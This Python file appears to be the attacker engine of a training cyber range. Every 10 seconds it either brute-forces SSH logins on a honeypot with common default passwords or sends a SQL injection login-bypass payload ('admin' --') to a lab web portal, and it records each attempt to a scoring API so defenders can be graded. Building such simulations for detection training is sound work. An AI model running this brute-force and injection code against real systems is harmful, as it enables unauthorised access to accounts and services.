import requests
import time
import schedule
import paramiko
import random
import os

# CONFIGURATION
CORE_HOST = os.getenv("CORE_HOST", "nebulax-core")
# Red's actions are GROUND TRUTH: recorded for the director/scoring, never
# visible to defenders. Blue has to find this activity from evidence.
CORE_API_URL = f"http://{CORE_HOST}:8000/truth/ingest"
TRUTH_HEADERS = {"X-Truth-Token": os.getenv("GROUND_TRUTH_TOKEN", "")}

# Targets
WEB_TARGET = os.getenv("WEB_TARGET", "http://nebulax-target-web:5000")
SSH_TARGET = os.getenv("SSH_TARGET", "nebulax-honeypot")
SSH_PORT = int(os.getenv("SSH_PORT", "2222"))

# Wordlists
USERS = ["admin", "root", "user", "guest", "support"]
PASSWORDS = [
    "123456", "password", "12345678", "admin", "password123", 
    "hunter2", "solarwinds123", "marketing2024", "satellite", "iloveyou"
]

def report_event(event_type, severity, details, target, technique="T1110", outcome=None, extra=None):
    """Record one action in GROUND TRUTH (what red actually did)."""
    event = {
        "event_meta": {
            "origin_module": "red.attack.engine",
            "event_type": event_type,
            "severity": severity,
            "classification": "SIMULATION"
        },
        "context": {
            "mitre_attack_id": technique,
            "related_asset_id": target
        },
        "payload": {"details": details, "outcome": outcome, **(extra or {})}
    }
    try:
        requests.post(CORE_API_URL, json=event, headers=TRUTH_HEADERS, timeout=2)
    except Exception:
        pass

BRUTE_FORCE_BURST = int(os.getenv("BRUTE_FORCE_BURST", "8"))

def try_ssh_login(user, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(SSH_TARGET, port=SSH_PORT, username=user, password=password,
                       timeout=2, banner_timeout=2, look_for_keys=False, allow_agent=False)
        client.close()
        return True
    except Exception:
        return False

def attack_ssh():
    """Password-guessing burst against the SSH service (T1110).

    Real brute-force tools send many guesses in quick succession; the burst
    stops early if a guess works. One ground-truth record per burst.
    """
    tried = []
    for _ in range(BRUTE_FORCE_BURST):
        user, password = random.choice(USERS), random.choice(PASSWORDS)
        tried.append(user)
        if try_ssh_login(user, password):
            print(f" [!] SSH SUCCESS after {len(tried)} guesses: {user}")
            report_event("EXPLOIT_SUCCESS", "HIGH", f"SSH login as {user}", "HONEYPOT-01",
                         technique="T1110", outcome="success",
                         extra={"attempts": len(tried), "username": user})
            return
        time.sleep(0.5)
    print(f" [*] SSH burst failed ({len(tried)} guesses)")
    report_event("ATTACK_ACTION", "MEDIUM", "SSH password guessing", "HONEYPOT-01",
                 technique="T1110", outcome="failure", extra={"attempts": len(tried)})

def attack_web():
    """SQL injection against the web portal login (T1190)."""
    payload = "admin' --"
    print(f" [*] Web Attack: SQLi on {WEB_TARGET}")
    success = False
    try:
        resp = requests.post(f"{WEB_TARGET}/login", data={
            "username": payload,
            "password": "random"
        }, timeout=2)
        success = "WELCOME" in resp.text
    except Exception:
        pass
    if success:
        print(" [!] Web SQLi SUCCESS")
        report_event("EXPLOIT_SUCCESS", "HIGH", "SQL injection login bypass", "WEB-PORTAL-01",
                     technique="T1190", outcome="success")
    else:
        report_event("ATTACK_ACTION", "MEDIUM", "SQL injection attempt", "WEB-PORTAL-01",
                     technique="T1190", outcome="failure")

def run_campaign():
    # Randomly choose an attack vector to keep logs interesting
    if random.random() > 0.5:
        attack_ssh()
    else:
        attack_web()

# Run aggressively (every 10 seconds)
print(" [ Red Team ] Hybrid Attack Engine Online. Targeting SSH & Web...")
schedule.every(10).seconds.do(run_campaign)

while True:
    schedule.run_pending()
    time.sleep(1)